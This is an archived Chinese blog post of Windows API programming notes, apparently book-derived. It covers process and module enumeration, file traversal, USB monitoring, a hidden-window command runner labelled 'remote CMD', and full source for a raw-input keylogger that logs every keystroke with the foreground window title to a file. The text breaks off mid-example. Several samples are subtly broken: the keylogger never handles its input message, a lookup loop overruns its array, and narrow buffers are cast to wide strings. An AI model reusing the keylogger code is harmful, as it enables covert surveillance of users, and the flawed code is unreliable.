---
title: WindowsAPI编程核心技术-功能技术
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/04/24/WindowsAPI%E7%BC%96%E7%A8%8B%E6%A0%B8%E5%BF%83%E6%8A%80%E6%9C%AF-%E5%8A%9F%E8%83%BD%E6%8A%80%E6%9C%AF
published_at: '2024-04-24'
archived_at: '2026-12-29'
category: 13-network-system
tags:
- Win内核安全
summary: WindowsAPI编程核心技术-功能技术进程遍历CreateToolhelp32Snapshot为进程/堆/模块/线程创立快照。 123456HANDLE WINAPI CreateToolhelp32Snapshot( DWORD
  dwFlags, //选项 TH32CS_SNAPPROCESS所有进程 TH32C...
license: 版权归原作者所有
content_hash: sha256:6313c9b26e7dc3f66ad67775b5a07234a417a5d511f0cd3cc9f7ca0a9a26b988
---

> **原文标题**：WindowsAPI编程核心技术-功能技术
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/04/24/WindowsAPI%E7%BC%96%E7%A8%8B%E6%A0%B8%E5%BF%83%E6%8A%80%E6%9C%AF-%E5%8A%9F%E8%83%BD%E6%8A%80%E6%9C%AF>
> **发布日期**：2024-04-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 进程遍历

### CreateToolhelp32Snapshot

为进程/堆/模块/线程创立快照。

```c++
HANDLE WINAPI CreateToolhelp32Snapshot(
    DWORD dwFlags,
    //选项 TH32CS_SNAPPROCESS所有进程 TH32CS_SNAPTHREAD所有线程 TH2CS_SNAPALL所有线程加进程 TH2CS_SNAPHEAPLIST所有th32ProcessID的堆 TH2CS_SNAPMODULE所有th32ProcessID的模块
    DWORD th32ProcessID
    //PID
)//成功返回快照句柄 失败INVALID_HANDLE_VALUE
```

### Process32First

系统快照中遇到的第一个进程信息。

```c++
BOOL WINAPI Process32First(
    _In_ HANDLE hSnapshot,
    _Out_ LPPROCESSENTRY32 lppe
)//成功TRUE 失败FALSE GetLastError返回ERROR_NO_MORE_FILES表示没有进程存在
```

### Process32Next

系统快照中下一个进程信息。

```c++
BOOL WINAPI Process32Next(
    _In_ HANDLE hSnapshot,
    _Out_ LPPROCESSENTRY32 lppe
)
```

### 例子

```c++
#include <TlHelp32.h>
BOOL EnumProcess(VOID) {
    PROCESSENTRY32 pe32 = { 0 };
    pe32.dwSize = sizeof(PROCESSENTRY32);
    HANDLE hProcessSnap = ::CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (INVALID_HANDLE_VALUE == hProcessSnap)
        return FALSE;
    BOOL bRet = ::Process32First(hProcessSnap, &pe32);
    while (bRet) {
        printf("[%d]\n[%s]\n", pe32.th32ProcessID, pe32.szExeFile);
        bRet = ::Process32Next(hProcessSnap, &pe32);
    };
    ::CloseHandle(hProcessSnap);
    return TRUE;
};
BOOL EnumThread(VOID) {
    THREADENTRY32 te32 = { 0 };
    te32.dwSize = sizeof(THREADENTRY32);
    // 获取全部线程快照
    HANDLE hThreadSnap = ::CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (INVALID_HANDLE_VALUE == hThreadSnap)
        return FALSE;
    // 获取快照中第一条信息
    BOOL bRet = ::Thread32First(hThreadSnap, &te32);
    while (bRet) {
        // 显示 Owner Process ID
        printf("[%d]\t", te32.th32OwnerProcessID);
        // 显示 Thread ID
        printf("[%d]\n", te32.th32ThreadID);
        // 获取快照中下一条信息
        bRet = ::Thread32Next(hThreadSnap, &te32);
    };
    // 关闭句柄
    ::CloseHandle(hThreadSnap);
    return TRUE;
};
BOOL EnumProcessModule(DWORD dwProcessId) {
    MODULEENTRY32 me32 = { 0 };
    me32.dwSize = sizeof(MODULEENTRY32);
    // 获取指定进程全部模块的快照
    HANDLE hModuleSnap = ::CreateToolhelp32Snapshot(TH32CS_SNAPMODULE, dwProcessId);
    if (INVALID_HANDLE_VALUE == hModuleSnap)
        return FALSE;
    // 获取快照中第一条信息
    BOOL bRet = ::Module32First(hModuleSnap, &me32);
    while (bRet) {
        // 显示 Process ID
        printf("[%d]\t", me32.th32ProcessID);
        // 显示 模块加载基址
        printf("[0x%p]\t", me32.modBaseAddr);
        // 显示 模块名称
        printf("[%s]\n", me32.szModule);
        // 获取快照中下一条信息
        bRet = ::Module32Next(hModuleSnap, &me32);
    };
    // 关闭句柄
    ::CloseHandle(hModuleSnap);
    return TRUE;
};
```

### NtQuerySystemInformation

```c++
#include <windows.h>
#include <winternl.h>
#include "resource.h"
#pragma comment(lib, "Ntdll.lib")
// 函数声明
INT_PTR CALLBACK DialogProc(HWND hwndDlg, UINT uMsg, WPARAM wParam, LPARAM lParam);
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    DialogBoxParam(hInstance, MAKEINTRESOURCE(IDD_MAIN), NULL, DialogProc, NULL);
    return 0;
};
INT_PTR CALLBACK DialogProc(HWND hwndDlg, UINT uMsg, WPARAM wParam, LPARAM lParam) {
    static HWND hwndEdit;
    LPVOID lpSystemInformation = NULL;
    PSYSTEM_PROCESS_INFORMATION pSPI = NULL;
    ULONG uReturnLength = 0;
    NTSTATUS status;
    TCHAR szBuf[64] = { 0 };
    switch (uMsg) {
        case WM_INITDIALOG: {
            hwndEdit = GetDlgItem(hwndDlg, IDC_EDIT_PROCESSLIST);
            return TRUE;
        };
        case WM_COMMAND: {
            switch (LOWORD(wParam)) {
                case IDC_BTN_GET: {
                    // 获取所需的缓冲区大小
                    status = NtQuerySystemInformation(SystemProcessInformation, NULL, 0, &uReturnLength);
                    // 分配合适大小的缓冲区再次调用，因为两次调用之间进程列表不一定相同，所以分配的大一倍
                    lpSystemInformation = new BYTE[uReturnLength * 2];
                    status = NtQuerySystemInformation(SystemProcessInformation, lpSystemInformation, uReturnLength * 2, &uReturnLength);
                    if (!NT_SUCCESS(status))
                        MessageBox(hwndDlg, TEXT("NtQuerySystemInformation调用失败"), TEXT("提示"), MB_OK);
                    // 遍历返回的进程信息列表
                    pSPI = (PSYSTEM_PROCESS_INFORMATION)lpSystemInformation;
                    while (TRUE) {
                        wsprintf(szBuf, TEXT("%d\t%s\r\n"), (UINT)(pSPI->UniqueProcessId), pSPI->ImageName.Buffer);
                        SendMessage(hwndEdit, EM_SETSEL, -1, -1);
                        SendMessage(hwndEdit, EM_REPLACESEL, TRUE, (LPARAM)szBuf);
                        // 如果已经遍历完毕
                        if (pSPI->NextEntryOffset == 0)
                            break;
                        // 指向下一个SYSTEM_PROCESS_INFORMATION结构
                        pSPI = (PSYSTEM_PROCESS_INFORMATION)((LPBYTE)pSPI + pSPI->NextEntryOffset);
                    };
                    delete[]lpSystemInformation;
                    break;
                };
                case IDCANCEL: {
                    EndDialog(hwndDlg, 0);
                    break;
                };
            };
            return TRUE;
        };
    };
    return FALSE;
};
```

## 文件遍历

### FindFirstFile

搜索文件或子目录。

```c++
HANDLE WINAPI FindFirstFile(
    _In_ LPCTSTR lpFileName,
    _Out_ LPWIN32_FIND_DATA lpFindFileData
)//成功返回句柄 失败返回INVALID_HANDLE_VALUE且lpFindFileData内容不好说
```

### FindNextFile

搜索文件。

```c++
BOOL WINAPI FindNextFile(
    _In_ HANDLE hFindFile,
    _Out_ LPWIN32_FIND_DATA lpFindFileData
)//成功非0 失败0
```

### WIN32_FIND_DATA

```c++
typedef struct _WIN32_FIND_DATA{
    DWORD dwFileAttributes;
    FILETIME ftCreationTime;
    FILETIME ftLastAccessTime;
    FILETIME ftLastWriteTime;
    DWORD nFileSizeHigh;
    DWORD nFileSizeLow;
    DWORD dwReserved0;
    DWORD dwReserved1;
    TCHAR cFileName[MAX_PATH]; //文件名
    TCHAR cAlternateFileName[14];
}WIN32_FIND_DATA,*PWIN32_FIND_DATA,*LPWIN32_FIND_DATA;
```

### 例子

遍历某个目录。

```c++
void SearchFile(char* pszDirectory) {
    DWORD dwBufferSize = 2048;
    char* pszFileName = NULL;
    char* pTempSrc = NULL;
    WIN32_FIND_DATA FileData = { 0 };
    BOOL bRet = FALSE;
    pszFileName = new char[dwBufferSize];
    pTempSrc = new char[dwBufferSize];
    ::wsprintf((LPWSTR)pszFileName, L"%s\\*.*", pszDirectory);
    HANDLE hFile = ::FindFirstFile(pszFileName, &FileData);
    if(INVALID_HANDLE_VALUE!=hFile)
        do {
            if ('.' == FileData.cFileName[0])
                continue;
            ::wsprintf((LPWSTR)pTempSrc, L"%s\\%s", pszDirectory, FileData.cFileName);
            if (FileData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
                SearchFile(pTempSrc);
            else
                printf("%s\n", pTempSrc);
        } while (::FindNextFile(hFile, &FileData));
        ::FindClose(hFile);
        delete[]pTempSrc;
        pTempSrc = NULL;
        delete[]pszFileName;
        pszFileName = NULL;
        return;
};
```

## 桌面截图

不会，略。

## 按键记录

### RegisterRawInputDevices

注册提供原始数据的设备。

```c++
BOOL WINAPI RegisterRawInputDevices(
    _In_ PCRAWINPUTDEVICE pRawinputDevices,
    _in_ UINT uiNumDevices,
    _In_ UINT cbSize
)//成功TRUE 失败FALSE
```

### tagRAWINPUTDEVICE

```c++
typedef struct tagRAWINPUTDEVICE{
    USHORT usUsagePage;
    USHORT usUsage;
    DWORD dwFlags;
    HWND hwndTarget;
}RAWINPUTDEVICE,*PRAWINPUTDEVICE,*LPRAWINPUTDEVICE;
```

### GetRawInputData

从指定设备获取原始输入。

```c++
UINT WINAPI GetRawInputData(
    _In_ HRAWINPUT hRawInput,
    _In_ UINT uiCommand,
    _Out_opt_ LPVOID pData,
    _Inout_ PUINT pcbSize,
    _In_ UINT cbSizeHeader
)//当pData为NULL时成功0失败(UINT)-1 当pData不为NULL时成功为复制到pData字节数失败(UINT)-1
```

### 例子

```c++
#define AddVKey(VK, VKName) { (VK), (VKName) }
struct VKeyInfo {
    USHORT VKey;
    LPCWSTR VKname;
};
static VKeyInfo vkis[] = {
        AddVKey(VK_LBUTTON, L"Left mouse button"),
        AddVKey(VK_RBUTTON, L"Right mouse button"),
        AddVKey(VK_CANCEL, L"Control-break processing"),
        AddVKey(0x04, L"Middle mouse button (three-button mouse)"),
        AddVKey(0x05, L"Windows 2000/XP: X1 mouse button"),
        AddVKey(0x06, L"Windows 2000/XP: X2 mouse button"),
        AddVKey(0x07, L"Undefined"),
        AddVKey(VK_BACK, L"BACKSPACE key"),
        AddVKey(VK_TAB, L"TAB key"),
        AddVKey(0x0A, L"Reserved"),
        AddVKey(0x0B, L"Reserved"),
        AddVKey(VK_CLEAR, L"CLEAR key"),
        AddVKey(VK_RETURN, L"ENTER key"),
        AddVKey(0x0E, L"Undefined"),
        AddVKey(0x0F, L"Undefined"),
        AddVKey(VK_SHIFT, L"SHIFT key"),
        AddVKey(VK_CONTROL, L"CTRL key"),
        AddVKey(VK_MENU, L"ALT key"),
        AddVKey(VK_PAUSE, L"PAUSE key"),
        AddVKey(VK_CAPITAL, L"CAPS LOCK key"),
        AddVKey(VK_KANA, L"Input Method Editor (IME) Kana mode"),
        AddVKey(VK_HANGUL, L"IME Hangul mode"),
        AddVKey(0x16, L"Undefined"),
        AddVKey(VK_JUNJA, L"IME Junja mode"),
        AddVKey(VK_FINAL, L"IME final mode"),
        AddVKey(VK_HANJA, L"IME Hanja mode"),
        AddVKey(VK_KANJI, L"IME Kanji mode"),
        AddVKey(0x1A, L"Undefined"),
        AddVKey(VK_ESCAPE, L"ESC key"),
        AddVKey(VK_CONVERT, L"IME convert"),
        AddVKey(VK_NONCONVERT, L"IME nonconvert"),
        AddVKey(VK_ACCEPT, L"IME accept"),
        AddVKey(VK_MODECHANGE, L"IME mode change request"),
        AddVKey(VK_SPACE, L"SPACEBAR"),
        AddVKey(VK_PRIOR, L"PAGE UP key"),
        AddVKey(VK_NEXT, L"PAGE DOWN key"),
        AddVKey(VK_END, L"END key"),
        AddVKey(VK_HOME, L"HOME key"),
        AddVKey(VK_LEFT, L"LEFT ARROW key"),
        AddVKey(VK_UP, L"UP ARROW key"),
        AddVKey(VK_RIGHT, L"RIGHT ARROW key"),
        AddVKey(VK_DOWN, L"DOWN ARROW key"),
        AddVKey(VK_SELECT, L"SELECT key"),
        AddVKey(VK_PRINT, L"PRINT key"),
        AddVKey(VK_EXECUTE, L"EXECUTE key"),
        AddVKey(VK_SNAPSHOT, L"PRINT SCREEN key"),
        AddVKey(VK_INSERT, L"INSERT key"),
        AddVKey(VK_DELETE, L"DEL key"),
        AddVKey(VK_HELP, L"HELP key"),
        AddVKey(0x30, L"0"),
        AddVKey(0x31, L"1"),
        AddVKey(0x32, L"2"),
        AddVKey(0x33, L"3"),
        AddVKey(0x34, L"4"),
        AddVKey(0x35, L"5"),
        AddVKey(0x36, L"6"),
        AddVKey(0x37, L"7"),
        AddVKey(0x38, L"8"),
        AddVKey(0x39, L"9"),
        AddVKey(0x3A, L"Undefined"),
        AddVKey(0x3B, L"Undefined"),
        AddVKey(0x3C, L"Undefined"),
        AddVKey(0x3D, L"Undefined"),
        AddVKey(0x3E, L"Undefined"),
        AddVKey(0x3F, L"Undefined"),
        AddVKey(0x40, L"Undefined"),
        AddVKey(0x41, L"A"),
        AddVKey(0x42, L"B"),
        AddVKey(0x43, L"C"),
        AddVKey(0x44, L"D"),
        AddVKey(0x45, L"E"),
        AddVKey(0x46, L"F"),
        AddVKey(0x47, L"G"),
        AddVKey(0x48, L"H"),
        AddVKey(0x49, L"I"),
        AddVKey(0x4A, L"J"),
        AddVKey(0x4B, L"K"),
        AddVKey(0x4C, L"L"),
        AddVKey(0x4D, L"M"),
        AddVKey(0x4E, L"N"),
        AddVKey(0x4F, L"O"),
        AddVKey(0x50, L"P"),
        AddVKey(0x51, L"Q"),
        AddVKey(0x52, L"R"),
        AddVKey(0x53, L"S"),
        AddVKey(0x54, L"T"),
        AddVKey(0x55, L"U"),
        AddVKey(0x56, L"V"),
        AddVKey(0x57, L"W"),
        AddVKey(0x58, L"X"),
        AddVKey(0x59, L"Y"),
        AddVKey(0x5A, L"Z"),
        AddVKey(VK_LWIN, L"Left Windows key (Microsoft Natural keyboard)"),
        AddVKey(VK_RWIN, L"Right Windows key (Natural keyboard)"),
        AddVKey(VK_APPS, L"Applications key (Natural keyboard)"),
        AddVKey(0x5E, L"Reserved"),
        AddVKey(VK_SLEEP, L"Computer Sleep key"),
        AddVKey(VK_NUMPAD0, L"Numeric keypad 0 key"),
        AddVKey(VK_NUMPAD1, L"Numeric keypad 1 key"),
        AddVKey(VK_NUMPAD2, L"Numeric keypad 2 key"),
        AddVKey(VK_NUMPAD3, L"Numeric keypad 3 key"),
        AddVKey(VK_NUMPAD4, L"Numeric keypad 4 key"),
        AddVKey(VK_NUMPAD5, L"Numeric keypad 5 key"),
        AddVKey(VK_NUMPAD6, L"Numeric keypad 6 key"),
        AddVKey(VK_NUMPAD7, L"Numeric keypad 7 key"),
        AddVKey(VK_NUMPAD8, L"Numeric keypad 8 key"),
        AddVKey(VK_NUMPAD9, L"Numeric keypad 9 key"),
        AddVKey(VK_MULTIPLY, L"Multiply key"),
        AddVKey(VK_ADD, L"Add key"),
        AddVKey(VK_SEPARATOR, L"Separator key"),
        AddVKey(VK_SUBTRACT, L"Subtract key"),
        AddVKey(VK_DECIMAL, L"Decimal key"),
        AddVKey(VK_DIVIDE, L"Divide key"),
        AddVKey(VK_F1, L"F1 key"),
        AddVKey(VK_F2, L"F2 key"),
        AddVKey(VK_F3, L"F3 key"),
        AddVKey(VK_F4, L"F4 key"),
        AddVKey(VK_F5, L"F5 key"),
        AddVKey(VK_F6, L"F6 key"),
        AddVKey(VK_F7, L"F7 key"),
        AddVKey(VK_F8, L"F8 key"),
        AddVKey(VK_F9, L"F9 key"),
        AddVKey(VK_F10, L"F10 key"),
        AddVKey(VK_F11, L"F11 key"),
        AddVKey(VK_F12, L"F12 key"),
        AddVKey(VK_F13, L"F13 key"),
        AddVKey(VK_F14, L"F14 key"),
        AddVKey(VK_F15, L"F15 key"),
        AddVKey(VK_F16, L"F16 key"),
        AddVKey(VK_F17, L"F17 key"),
        AddVKey(VK_F18, L"F18 key"),
        AddVKey(VK_F19, L"F19 key"),
        AddVKey(VK_F20, L"F20 key"),
        AddVKey(VK_F21, L"F21 key"),
        AddVKey(VK_F22, L"F22 key"),
        AddVKey(VK_F23, L"F23 key"),
        AddVKey(VK_F24, L"F24 key"),
        AddVKey(0x88, L"Unassigned"),
        AddVKey(0x89, L"Unassigned"),
        AddVKey(0x8A, L"Unassigned"),
        AddVKey(0x8B, L"Unassigned"),
        AddVKey(0x8C, L"Unassigned"),
        AddVKey(0x8D, L"Unassigned"),
        AddVKey(0x8E, L"Unassigned"),
        AddVKey(0x8F, L"Unassigned"),
        AddVKey(VK_NUMLOCK, L"NUM LOCK key"),
        AddVKey(VK_SCROLL, L"SCROLL LOCK key"),
        AddVKey(0x92, L"OEM specific"),
        AddVKey(0x93, L"OEM specific"),
        AddVKey(0x94, L"OEM specific"),
        AddVKey(0x95, L"OEM specific"),
        AddVKey(0x96, L"OEM specific"),
        AddVKey(0x97, L"Unassigned"),
        AddVKey(0x98, L"Unassigned"),
        AddVKey(0x99, L"Unassigned"),
        AddVKey(0x9A, L"Unassigned"),
        AddVKey(0x9B, L"Unassigned"),
        AddVKey(0x9C, L"Unassigned"),
        AddVKey(0x9D, L"Unassigned"),
        AddVKey(0x9E, L"Unassigned"),
        AddVKey(0x9F, L"Unassigned"),
        AddVKey(VK_LSHIFT, L"Left SHIFT key"),
        AddVKey(VK_RSHIFT, L"Right SHIFT key"),
        AddVKey(VK_LCONTROL, L"Left CONTROL key"),
        AddVKey(VK_RCONTROL, L"Right CONTROL key"),
        AddVKey(VK_LMENU, L"Left MENU key"),
        AddVKey(VK_RMENU, L"Right MENU key"),
        AddVKey(0xA6, L"Windows 2000/XP: Browser Back key"),
        AddVKey(0xA7, L"Windows 2000/XP: Browser Forward key"),
        AddVKey(0xA8, L"Windows 2000/XP: Browser Refresh key"),
        AddVKey(0xA9, L"Windows 2000/XP: Browser Stop key"),
        AddVKey(0xAA, L"Windows 2000/XP: Browser Search key"),
        AddVKey(0xAB, L"Windows 2000/XP: Browser Favorites key"),
        AddVKey(0xAC, L"Windows 2000/XP: Browser Start and Home key"),
        AddVKey(0xAD, L"Windows 2000/XP: Volume Mute key"),
        AddVKey(0xAE, L"Windows 2000/XP: Volume Down key"),
        AddVKey(0xAF, L"Windows 2000/XP: Volume Up key"),
        AddVKey(0xB0, L"Windows 2000/XP: Next Track key"),
        AddVKey(0xB1, L"Windows 2000/XP: Previous Track key"),
        AddVKey(0xB2, L"Windows 2000/XP: Stop Media key"),
        AddVKey(0xB3, L"Windows 2000/XP: Play/Pause Media key"),
        AddVKey(0xB4, L"Windows 2000/XP: Start Mail key"),
        AddVKey(0xB5, L"Windows 2000/XP: Select Media key"),
        AddVKey(0xB6, L"Windows 2000/XP: Start Application 1 key"),
        AddVKey(0xB7, L"Windows 2000/XP: Start Application 2 key"),
        AddVKey(0xB8, L"Reserved"),
        AddVKey(0xB9, L"Reserved"),
        AddVKey(VK_OEM_1, L"Used for miscellaneous characters; it can vary by keyboard."
                          L"Windows 2000/XP: For the US standard keyboard, the \';:\' key"),
        AddVKey(VK_OEM_PLUS, L"Windows 2000/XP: For any country/region, the \'+\' key"),
        AddVKey(VK_OEM_COMMA, L"Windows 2000/XP: For any country/region, the \',\' key"),
        AddVKey(VK_OEM_MINUS, L"Windows 2000/XP: For any country/region, the \'-\' key"),
        AddVKey(VK_OEM_PERIOD, L"Windows 2000/XP: For any country/region, the \'.\' key"),
        AddVKey(VK_OEM_2, L"Used for miscellaneous characters; it can vary by keyboard.L"
                          L"Windows 2000/XP: For the US standard keyboard, the \'/?\' key"),
        AddVKey(VK_OEM_3, L"Used for miscellaneous characters; it can vary by keyboard.L"
                          L"Windows 2000/XP: For the US standard keyboard, the \'`~\' key"),
        AddVKey(0xC1, L"Reserved"),
        AddVKey(0xC2, L"Reserved"),
        AddVKey(0xC3, L"Reserved"),
        AddVKey(0xC4, L"Reserved"),
        AddVKey(0xC5, L"Reserved"),
        AddVKey(0xC6, L"Reserved"),
        AddVKey(0xC7, L"Reserved"),
        AddVKey(0xC8, L"Reserved"),
        AddVKey(0xC9, L"Reserved"),
        AddVKey(0xCA, L"Reserved"),
        AddVKey(0xCB, L"Reserved"),
        AddVKey(0xCC, L"Reserved"),
        AddVKey(0xCD, L"Reserved"),
        AddVKey(0xCE, L"Reserved"),
        AddVKey(0xCF, L"Reserved"),
        AddVKey(0xD0, L"Reserved"),
        AddVKey(0xD1, L"Reserved"),
        AddVKey(0xD2, L"Reserved"),
        AddVKey(0xD3, L"Reserved"),
        AddVKey(0xD4, L"Reserved"),
        AddVKey(0xD5, L"Reserved"),
        AddVKey(0xD6, L"Reserved"),
        AddVKey(0xD7, L"Reserved"),
        AddVKey(0xD8, L"Unassigned"),
        AddVKey(0xD9, L"Unassigned"),
        AddVKey(0xDA, L"Unassigned"),
        AddVKey(VK_OEM_4, L"Used for miscellaneous characters; it can vary by keyboard."
                          L"Windows 2000/XP: For the US standard keyboard, the \'[{\' key"),
        AddVKey(VK_OEM_5, L"Used for miscellaneous characters; it can vary by keyboard.L"
                          L"Windows 2000/XP: For the US standard keyboard, the \'\\|\' key"),
        AddVKey(VK_OEM_6, L"Used for miscellaneous characters; it can vary by keyboard.L"
                          L"Windows 2000/XP: For the US standard keyboard, the \']}\' key"),
        AddVKey(VK_OEM_7, L"Used for miscellaneous characters; it can vary by keyboard.L"
                          L"Windows 2000/XP: For the US standard keyboard, the \'single-quote/double-quote\' key"),
        AddVKey(VK_OEM_8, L"Used for miscellaneous characters; it can vary by keyboard."),
        AddVKey(0xE0, L"Reserved"),
        AddVKey(0xE1, L"OEM specific"),
        AddVKey(VK_OEM_102, L"Windows 2000/XP: Either the angle bracket key or the backslash key on the RT 102-key keyboard"),
        AddVKey(0xE3, L"OEM specific"),
        AddVKey(0xE4, L"OEM specific"),
        AddVKey(VK_PROCESSKEY, L"Windows 95/98/Me, Windows NT 4.0, Windows 2000/XP: IME PROCESS key"),
        AddVKey(0xE6, L"OEM specific"),
        AddVKey(0xE7, L"Windows 2000/XP: Used to pass Unicode characters as if they were keystrokes. The VK_PACKET key is the low word of a 32-bit Virtual Key value used for non-keyboard input methods. For more information, see Remark in KEYBDINPUT, SendInput, WM_KEYDOWN, and WM_KEYUP"),
        AddVKey(0xE8, L"Unassigned"),
        AddVKey(0xE9, L"OEM specific"),
        AddVKey(0xEA, L"OEM specific"),
        AddVKey(0xEB, L"OEM specific"),
        AddVKey(0xEC, L"OEM specific"),
        AddVKey(0xED, L"OEM specific"),
        AddVKey(0xEF, L"OEM specific"),
        AddVKey(0xF0, L"OEM specific"),
        AddVKey(0xF1, L"OEM specific"),
        AddVKey(0xF2, L"OEM specific"),
        AddVKey(0xF3, L"OEM specific"),
        AddVKey(0xF4, L"OEM specific"),
        AddVKey(0xF5, L"OEM specific"),
        AddVKey(VK_ATTN, L"Attn key"),
        AddVKey(VK_CRSEL, L"CrSel key"),
        AddVKey(VK_EXSEL, L"ExSel key"),
        AddVKey(VK_EREOF, L"Erase EOF key"),
        AddVKey(VK_PLAY, L"Play key"),
        AddVKey(VK_ZOOM, L"Zoom key"),
        AddVKey(VK_NONAME, L"Reserved"),
        AddVKey(VK_PA1, L"PA1 key"),
        AddVKey(VK_OEM_CLEAR, L"Clear key"),
        AddVKey(0xFF, L"Unknown Virtual-Key Code")
};
BOOL Init(HWND hWnd) {
    RAWINPUTDEVICE rawinputDevice = { 0 };
    rawinputDevice.usUsagePage = 0x01;
    rawinputDevice.usUsage = 0x06;
    rawinputDevice.dwFlags = RIDEV_INPUTSINK;
    rawinputDevice.hwndTarget = hWnd;
    BOOL bRet = ::RegisterRawInputDevices(&rawinputDevice, 1, sizeof(rawinputDevice));
    if (FALSE == bRet)
        return FALSE;
    return TRUE;
};
LPCWSTR GetKeyName(USHORT VKey) {
    INT i = 0;
    for (i = 0; i < sizeof(vkis); i++)
        if (VKey == vkis[i].VKey)
            return vkis[i].VKname;
    return vkis[--i].VKname;
};
VOID SaveKey(USHORT usVKey) {
    WCHAR szKey[MAX_PATH] = { 0 };
    WCHAR szTitle[MAX_PATH] = { 0 };
    WCHAR szText[MAX_PATH] = { 0 };
    FILE* fp = NULL;
    HWND hForegroundWnd = ::GetForegroundWindow();
    ::GetWindowText(hForegroundWnd, szTitle, 256);
    ::lstrcpy(szKey, GetKeyName(usVKey));
    ::wsprintf(szText, L"[%s]%s\r\n", szTitle, szKey);
    ::fopen_s(&fp, "keylog.txt", "a+");
    if (NULL == fp)
        return;
    ::fwrite(szText, (1 + ::lstrlen(szText)), 1, fp);
    ::fclose(fp);
    return;
};
BOOL GetData(LPARAM lParam) {
    RAWINPUT rawinputData = { 0 };
    UINT uiSize = sizeof(rawinputData);
    ::GetRawInputData((HRAWINPUT)lParam, RID_INPUT, &rawinputData, &uiSize, sizeof(RAWINPUTHEADER));
    if (RIM_TYPEKEYBOARD == rawinputData.header.dwType)
        if ((WM_KEYDOWN == rawinputData.data.keyboard.Message) || (WM_SYSKEYDOWN == rawinputData.data.keyboard.Message))
            SaveKey(rawinputData.data.keyboard.VKey);
    return TRUE;
};
BOOL CALLBACK ProgMainDlg(HWND hWnd, UINT uiMsg, WPARAM wParam, LPARAM lParam) {
    if (WM_INITDIALOG == uiMsg)
        Init(hWnd);
    else if (WM_CLOSE == uiMsg)
        ::EndDialog(hWnd, NULL);
    else if (WM_CLOSE == uiMsg)
        GetData(lParam);
    return FALSE;
};
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, INT nShowCmd) {
    ::DialogBoxParam(hInstance, (LPCWSTR)101, NULL, (DLGPROC)ProgMainDlg, NULL);
    ::ExitProcess(NULL);
    return 0;
};
```

## 远程CMD

### CreatePipe

创建匿名管道。

```c++
BOOL WINAPI CreatePipe(
    _Out_ PHANDLE hReadPipe,
    //可读管道数据文件句柄
    _Out_ PHANDLE hWritePipe,
    //可写管道数据文件句柄
    _In_opt_ LPSECURITY_ATTRIBUTES lpPipeAttributes,
    _In_ DWORD nSize
    //管道缓冲区大小
)//成功非0 失败0
```

### 例子

匿名管道可选择一个写端一个读端，具名管道可随意，但同一时间只有一个写端一个读端。

```c++
BOOL PipeCmd(PTCHAR cmd_str, string& outbuf) {
    BOOL bRet = FALSE;
    HANDLE hReadPipe = NULL;
    HANDLE hWritePipe = NULL;
    SECURITY_ATTRIBUTES securityAttributes = { 0 };
    STARTUPINFO si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    securityAttributes.bInheritHandle = TRUE;
    securityAttributes.nLength = sizeof(securityAttributes);
    securityAttributes.lpSecurityDescriptor = NULL;
    bRet = ::CreatePipe(&hReadPipe, &hWritePipe, &securityAttributes, 0);
    if (FALSE == bRet)
        return FALSE;
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdError = hWritePipe; //输出重定向到匿名管道写端
    si.hStdOutput = hWritePipe;
    bRet = ::CreateProcess(NULL, cmd_str, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);
    if (FALSE == bRet)
        return FALSE;
    ::WaitForSingleObject(pi.hThread, INFINITE);
    ::WaitForSingleObject(pi.hProcess, INFINITE);
    while (TRUE) {
        char buf[2048]={0};
        DWORD readbytes = 0;
        DWORD availbytes = 0;
        if (!PeekNamedPipe(hReadPipe, NULL, 0, NULL, &availbytes, NULL))
            break;
        if (!availbytes)
            break;
        if (!ReadFile(hReadPipe, buf, min(sizeof(buf) - 1, availbytes), &readbytes, NULL) || !readbytes) //从管道中读
            break;
        buf[readbytes] = 0;
        outbuf += buf;
    };
    ::CloseHandle(pi.hThread);
    ::CloseHandle(pi.hProcess);
    ::CloseHandle(hWritePipe);
    ::CloseHandle(hReadPipe);
    return TRUE;
};
int main(int argc,char* argv[]) {
    TCHAR cmd_str[] = L"ping 127.0.0.1";
    string outbuf;
    if (false == PipeCmd(cmd_str, outbuf))
        printf("pipe cmd error.");
    else
        printf("CMD执行结果为:% s", outbuf.c_str());
    system("pause");
    return 0;
};
```

## U盘监控

### WM_DEVICECHANGE消息/WindowProc

通知应用程序对设备或计算机的硬件配置进行更改。

```c++
LRESULT CALLBACK WindowProc(
    HWND hwnd,
    UINT uMsg,
    WPARAM wParam,
    //发生的事件
    LPARAM lParam
)//成功TRUE 拒绝BROADCAST_QUERY_DENY
```

### _DEV_BROADCAST_HDR

略。

### DEV_BROADCAST_VOLUMN

略。

### 例子

```c++
#include <Dbt.h>
LRESULT OnDeviceChange(WPARAM wParam, LPARAM lParam) {
    switch (wParam) {
    case DBT_DEVICEARRIVAL: { //设备插入
        PDEV_BROADCAST_HDR lpdb = (PDEV_BROADCAST_HDR)lParam;
        if (DBT_DEVTYP_VOLUME == lpdb->dbch_devicetype) { //逻辑卷
            PDEV_BROADCAST_VOLUME lpdbv = (PDEV_BROADCAST_VOLUME)lpdb;
            DWORD dwDriverMask = lpdbv->dbcv_unitmask; //逻辑单元掩码
            DWORD dwTemp = 1;
            char szDriver[4] = "A:\\";
            for (szDriver[0] = 'A'; szDriver[0] <= 'Z'; szDriver[0]++) {
                if (0 < (dwTemp & dwDriverMask))
                    ::MessageBox(NULL, (LPCWSTR)szDriver, L"设备已插入", MB_OK); //szDriver即为盘符
                dwTemp <<= 1;
            };
        };
        break;
    };
    case DBT_DEVICEREMOVECOMPLETE: //设备移除
